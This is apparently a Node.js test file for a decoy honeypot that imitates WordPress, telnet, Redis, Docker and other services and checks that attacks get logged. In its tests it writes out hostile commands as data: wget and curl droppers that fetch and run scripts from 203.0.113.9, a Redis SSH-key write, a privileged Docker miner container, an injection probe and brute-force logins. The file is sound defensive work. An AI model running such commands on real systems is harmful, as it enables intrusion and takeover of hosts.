// Run: node --test honeypot.test.mjs
// Starts the honeypot on spare local ports with a mock GoalStream API, then
// attacks every service and checks what gets recorded and forwarded.
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import fs from 'node:fs';
import http from 'node:http';
import net from 'node:net';
import os from 'node:os';
import path from 'node:path';

const SECRET = crypto.randomBytes(16).toString('hex');
const BASE = 41000 + Math.floor(Math.random() * 2000);
const PORTS = { HTTP_PORT: 0, TELNET_PORT: 1, FTP_PORT: 2, SMTP_PORT: 3, MYSQL_PORT: 4, REDIS_PORT: 5, DOCKER_PORT: 6, ELASTIC_PORT: 7, RDP_PORT: 8, VNC_PORT: 9, SMB_PORT: 10, MSSQL_PORT: 11, POSTGRES_PORT: 12, MONGODB_PORT: 13 };
const port = (k) => BASE + PORTS[k];
const received = [];
let badSignatures = 0;
let api;
let hp;

before(async () => {
  // Mock GoalStream API: checks the signature exactly like server/honeypotIngest.ts.
  api = http.createServer((req, res) => {
    const chunks = [];
    req.on('data', (c) => chunks.push(c));
    req.on('end', () => {
      const raw = Buffer.concat(chunks);
      const ts = req.headers['x-honeypot-timestamp'];
      const want = crypto.createHmac('sha256', SECRET).update(`${ts}.`).update(raw).digest('hex');
      if (want !== req.headers['x-honeypot-signature']) { badSignatures += 1; res.writeHead(401); return res.end(); }
      const body = JSON.parse(raw.toString());
      if (req.url.endsWith('/tokens')) {
        res.writeHead(200, { 'Content-Type': 'application/json' });
        return res.end(JSON.stringify({ jwt_secret: 'a'.repeat(64), tokens: Array.from({ length: body.count }, (_, i) => ({ id: `tok${String(i).padStart(5, 'a')}`.slice(0, 8), apiKey: `gsk_live_tok${i}`, username: 'ops-x', email: 'ops-x@goalstream.pro', password: 'P', dbPassword: 'D', rapidApiKey: 'R', smtpPassword: 'S' })) }));
      }
      received.push(...body.events);
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end('{"ok":true}');
    });
  });
  await new Promise((r) => api.listen(0, '127.0.0.1', r));
  Object.assign(process.env, Object.fromEntries(Object.keys(PORTS).map((k) => [k, String(port(k))])), {
    HONEYPOT_BIND: '127.0.0.1', HONEYPOT_API: `http://127.0.0.1:${api.address().port}/api/honeypot`, HONEYPOT_SECRET: SECRET,
    HONEYPOT_LOG_DIR: fs.mkdtempSync(path.join(os.tmpdir(), 'hp-')), HONEYPOT_NAME: 'test-hp', HONEYPOT_FLUSH_SECONDS: '3600', HONEYPOT_PROFILE: 'all', HONEYPOT_SITE_TITLE: 'Ops Notes',
  });
  hp = await import('./honeypot.mjs');
  hp.start();
  await new Promise((r) => setTimeout(r, 400));
});

after(async () => {
  await hp.stop();
  api.close();
});

/** Talk to a TCP service: send each line after the reply, return everything received. */
function talk(p, steps, { wait = 250 } = {}) {
  return new Promise((resolve) => {
    const s = net.connect(p, '127.0.0.1');
    let got = '';
    s.on('data', (d) => { got += d.toString('latin1'); });
    s.on('error', () => {});
    let i = 0;
    const next = () => {
      if (i >= steps.length) { setTimeout(() => { s.destroy(); resolve(got); }, wait); return; }
      const step = steps[i++];
      s.write(step);
      setTimeout(next, wait);
    };
    s.on('connect', () => setTimeout(next, wait));
  });
}

function httpReq(p, method, urlPath, body, headers = {}) {
  return new Promise((resolve, reject) => {
    const req = http.request({ host: '127.0.0.1', port: p, method, path: urlPath, headers: { 'User-Agent': 'zgrab/0.x', ...headers } }, (res) => {
      let t = '';
      res.on('data', (d) => { t += d; });
      res.on('end', () => resolve({ status: res.statusCode, body: t, headers: res.headers }));
    });
    req.on('error', reject);
    req.end(body);
  });
}

test('pure helpers', () => {
  assert.deepEqual([...hp.stripTelnet(Buffer.from([0xff, 0xfd, 0x01, 0x72, 0x6f, 0xff, 0xff, 0x6f]))], [0x72, 0x6f, 0xff, 0x6f]);
  const st = { cwd: '/root', tokenIds: [] };
  assert.equal(hp.fakeShell('whoami', st), 'root');
  assert.match(hp.fakeShell('uname -a', st), /Linux srv-db02/);
  assert.match(hp.fakeShell('wget http://203.0.113.9/x.sh', st), /Connection timed out/);
  assert.match(hp.fakeShell('./x.sh', st), /Permission denied/);
  assert.match(hp.fakeShell('nmap -sS 10.0.0.0/8', st), /command not found/);
  const [cmds, rest] = hp.parseResp(Buffer.from('*3\r\n$6\r\nCONFIG\r\n$3\r\nSET\r\n$3\r\ndir\r\nPING\r\n*2\r\n$4\r\nAU'));
  assert.deepEqual(cmds, [['CONFIG', 'SET', 'dir'], ['PING']]);
  assert.equal(rest.toString(), '*2\r\n$4\r\nAU');
  assert.equal(hp.inspectRaw('rdp', Buffer.from('\x03\x00\x00\x2bCookie: mstshash=administr\r\n', 'latin1')).username, 'administr');
  assert.deepEqual(hp.PROFILES.web, ['http', 'ftp', 'mysql', 'smtp']);
});

test('every service answers like the real thing and records the attacker', async () => {
  // Web decoy
  const env = await httpReq(port('HTTP_PORT'), 'GET', '/.env');
  assert.equal(env.status, 200);
  assert.match(env.body, /ADMIN_API_KEY=gsk_live_tok/);
  const wp = await httpReq(port('HTTP_PORT'), 'POST', '/wp-login.php', 'log=admin&pwd=hunter2', { 'Content-Type': 'application/x-www-form-urlencoded' });
  assert.match(wp.body, /incorrect/);
  const probe = await httpReq(port('HTTP_PORT'), 'GET', '/cgi-bin/x?cmd=wget%20http://203.0.113.9/a.sh');
  assert.equal(probe.status, 404);

  // Telnet: fail once, then "get in" and run a dropper
  const tel = await talk(port('TELNET_PORT'), ['root\r\n', 'root\r\n', 'root\r\n', 'admin123\r\n', 'uname -a\r\n', 'cd /tmp; wget http://203.0.113.9/bot.arm7 -O b; chmod +x b; ./b\r\n', 'cat .env\r\n', 'exit\r\n']);
  assert.match(tel, /Login incorrect/);
  assert.match(tel, /root@srv-db02/);
  assert.match(tel, /Connection timed out/);
  assert.match(tel, /DB_PASSWORD=/);

  // FTP, SMTP
  assert.match(await talk(port('FTP_PORT'), ['USER anonymous\r\n', 'PASS a@b.c\r\n', 'QUIT\r\n']), /530 Login incorrect/);
  const b64 = (s) => Buffer.from(s).toString('base64');
  const mail = await talk(port('SMTP_PORT'), ['EHLO x\r\n', 'AUTH LOGIN\r\n', `${b64('info@victim.example')}\r\n`, `${b64('Passw0rd')}\r\n`, 'MAIL FROM:<a@b.c>\r\n', 'RCPT TO:<x@y.z>\r\n', 'QUIT\r\n']);
  assert.match(mail, /535 5\.7\.8/);
  assert.match(mail, /554 5\.7\.1 Relay access denied/);

  // Redis: the classic "write an SSH key via CONFIG SET" attack
  const red = await talk(port('REDIS_PORT'), ['AUTH foobared\r\n', '*4\r\n$6\r\nCONFIG\r\n$3\r\nSET\r\n$3\r\ndir\r\n$11\r\n/root/.ssh/\r\n']);
  assert.match(red, /WRONGPASS/);
  assert.match(red, /NOAUTH/);

  // Docker API: an attacker starting a crypto-miner container
  const dk = await httpReq(port('DOCKER_PORT'), 'POST', '/v1.43/containers/create', JSON.stringify({ Image: 'alpine', Cmd: ['sh', '-c', 'wget http://203.0.113.9/xmrig'], HostConfig: { Binds: ['/:/host'], Privileged: true } }), { 'Content-Type': 'application/json' });
  assert.equal(dk.status, 201);
  assert.equal((await httpReq(port('DOCKER_PORT'), 'GET', '/version')).status, 200);
  assert.match((await httpReq(port('ELASTIC_PORT'), 'GET', '/')).body, /You Know, for Search/);

  // MySQL greeting, raw RDP / VNC
  assert.match(await talk(port('MYSQL_PORT'), []), /8\.0\.36/);
  await talk(port('RDP_PORT'), ['\x03\x00\x00\x2bCookie: mstshash=administrator\r\n'], { wait: 300 });
  assert.match(await talk(port('VNC_PORT'), ['RFB 003.008\n']), /RFB 003\.008/);

  await new Promise((r) => setTimeout(r, 500));   // let the last connections finish closing
  await hp.flush();
  const by = (proto, kind) => received.filter((e) => e.proto === proto && (!kind || e.kind === kind));
  assert.equal(badSignatures, 0);
  assert.ok(by('http', 'bait').some((e) => e.summary === 'GET /.env' && e.token_id), 'bait .env with a token id');
  assert.ok(by('http', 'login').some((e) => e.detail.tried.includes('admin / hunter2')), 'WordPress login');
  assert.ok(by('http').some((e) => e.severity === 'high' && /cgi-bin/.test(e.summary)), 'exploit probe flagged');
  const telLogin = by('telnet', 'login')[0];
  assert.equal(telLogin.detail.attempts, 2);
  assert.ok(by('telnet', 'download').some((e) => e.severity === 'high' && e.detail.urls.includes('http://203.0.113.9/bot.arm7')), 'dropper URL');
  assert.ok(by('telnet', 'bait').some((e) => e.token_id), 'shell .env linked to a token');
  assert.ok(by('ftp', 'login').some((e) => e.detail.tried.includes('anonymous / a@b.c')));
  assert.ok(by('smtp', 'login').some((e) => e.detail.tried.includes('info@victim.example / Passw0rd')));
  assert.ok(by('smtp', 'relay').length >= 2);
  assert.ok(by('redis', 'login').some((e) => e.detail.tried.includes('default / foobared')));
  assert.ok(by('redis', 'command').some((e) => e.severity === 'high' && /CONFIG SET dir/.test(e.summary)));
  const create = by('docker', 'exploit')[0];
  assert.match(create.summary, /create container alpine: sh -c wget/);
  assert.equal(create.detail.privileged, true);
  assert.equal(create.severity, 'high');
  assert.ok(by('rdp').some((e) => e.detail.username === 'administrator'));
  assert.ok(by('vnc').some((e) => e.detail.client_version === 'RFB 003.008'));
});

test('cowrie log lines become events', async () => {
  received.length = 0;
  hp.fromCowrie(JSON.stringify({ eventid: 'cowrie.login.failed', src_ip: '198.51.100.7', dst_port: 22, username: 'root', password: '123456' }));
  hp.fromCowrie(JSON.stringify({ eventid: 'cowrie.login.success', src_ip: '198.51.100.7', dst_port: 22, username: 'root', password: 'admin' }));
  hp.fromCowrie(JSON.stringify({ eventid: 'cowrie.command.input', src_ip: '198.51.100.7', input: 'curl -s http://203.0.113.9/k.sh | sh', session: 'abc' }));
  hp.fromCowrie(JSON.stringify({ eventid: 'cowrie.session.file_download', src_ip: '198.51.100.7', url: 'http://203.0.113.9/k.sh', shasum: 'f'.repeat(64) }));
  hp.fromCowrie('not json');
  await hp.flush();
  const ssh = received.filter((e) => e.proto === 'ssh');
  assert.equal(ssh.find((e) => e.kind === 'login').detail.attempts, 2);
  assert.ok(ssh.some((e) => e.kind === 'download' && e.severity === 'high' && /k\.sh/.test(e.summary)));
  assert.ok(ssh.filter((e) => e.kind === 'download').length >= 2);
});

test('the web persona tells one consistent story', async () => {
  const P = port('HTTP_PORT');
  const form = { 'Content-Type': 'application/x-www-form-urlencoded' };
  const home = await httpReq(P, 'GET', '/');
  assert.equal(home.status, 200);
  assert.equal(home.headers.server, 'Apache/2.4.52 (Ubuntu)');
  assert.equal(home.headers['keep-alive'], 'timeout=5, max=100');
  assert.match(home.headers.link, /rel="https:\/\/api\.w\.org\/"/);
  assert.match(home.body, /<meta name="generator" content="WordPress 6\.4\.3" \/>/);
  assert.equal(home.headers['x-powered-by'], undefined);

  const login = await httpReq(P, 'GET', '/wp-login.php');
  assert.equal(login.headers.expires, 'Wed, 11 Jan 1984 05:00:00 GMT');
  assert.match(String(login.headers['set-cookie']), /wordpress_test_cookie=WP%20Cookie%20check/);
  assert.match(login.body, /name="loginform" id="loginform"/);
  assert.match((await httpReq(P, 'POST', '/wp-login.php', 'log=editor&pwd=x', form)).body, /The username <strong>editor<\/strong> is not registered on this site/);
  const xss = await httpReq(P, 'POST', '/wp-login.php', `log=${encodeURIComponent('<script>alert(1)</script>')}&pwd=x`, form);
  assert.doesNotMatch(xss.body, /<script>alert/);
  assert.match(xss.body, /&lt;script&gt;alert\(1\)&lt;\/script&gt;/);

  const users = await httpReq(P, 'GET', '/wp-json/wp/v2/users');
  assert.equal(JSON.parse(users.body)[0].slug, 'admin');
  const author = await httpReq(P, 'GET', '/?author=1');
  assert.equal(author.status, 301);
  assert.match(author.headers.location, /\/author\/admin\/$/);
  const missing = await httpReq(P, 'GET', '/some/missing/page');
  assert.equal(missing.status, 404);
  assert.match(missing.body, /Page not found/);
  const ht = await httpReq(P, 'GET', '/.htaccess');
  assert.equal(ht.status, 403);
  assert.match(ht.body, /<address>Apache\/2\.4\.52 \(Ubuntu\) Server at 127\.0\.0\.1 Port 80<\/address>/);
  assert.equal((await httpReq(P, 'GET', '/wp-admin/')).status, 302);
  assert.equal((await httpReq(P, 'GET', '/xmlrpc.php')).status, 405);
  assert.equal((await httpReq(P, 'GET', '/adminer.php')).status, 404);   // only phpMyAdmin is "installed"

  const multicall = `<?xml version="1.0"?><methodCall><methodName>system.multicall</methodName><params><param><value><array><data>
    <value><struct><member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>123456</string></value></data></array></value></member></struct></value>
    <value><struct><member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>password1</string></value></data></array></value></member></struct></value>
  </data></array></value></param></params></methodCall>`;
  const rpc = await httpReq(P, 'POST', '/xmlrpc.php', multicall, { 'Content-Type': 'text/xml' });
  assert.equal((rpc.body.match(/Incorrect username or password\./g) ?? []).length, 2);

  assert.equal((await httpReq(P, 'GET', '/phpmyadmin')).status, 301);
  const pma = await httpReq(P, 'POST', '/phpmyadmin/index.php', 'pma_username=root&pma_password=toor&server=1', form);
  assert.match(pma.body, /mysqli::real_connect\(\): \(HY000\/1045\): Access denied for user 'root'@'localhost'/);
  assert.match(String(pma.headers['set-cookie']), /phpMyAdmin=/);

  await new Promise((r) => setTimeout(r, 300));
  received.length = 0;
  await hp.flush();
  const tried = received.filter((e) => e.proto === 'http' && e.kind === 'login').flatMap((e) => e.detail.tried);
  for (const t of ['editor / x', 'admin / 123456', 'admin / password1', 'root / toor']) assert.ok(tried.includes(t), t);
});
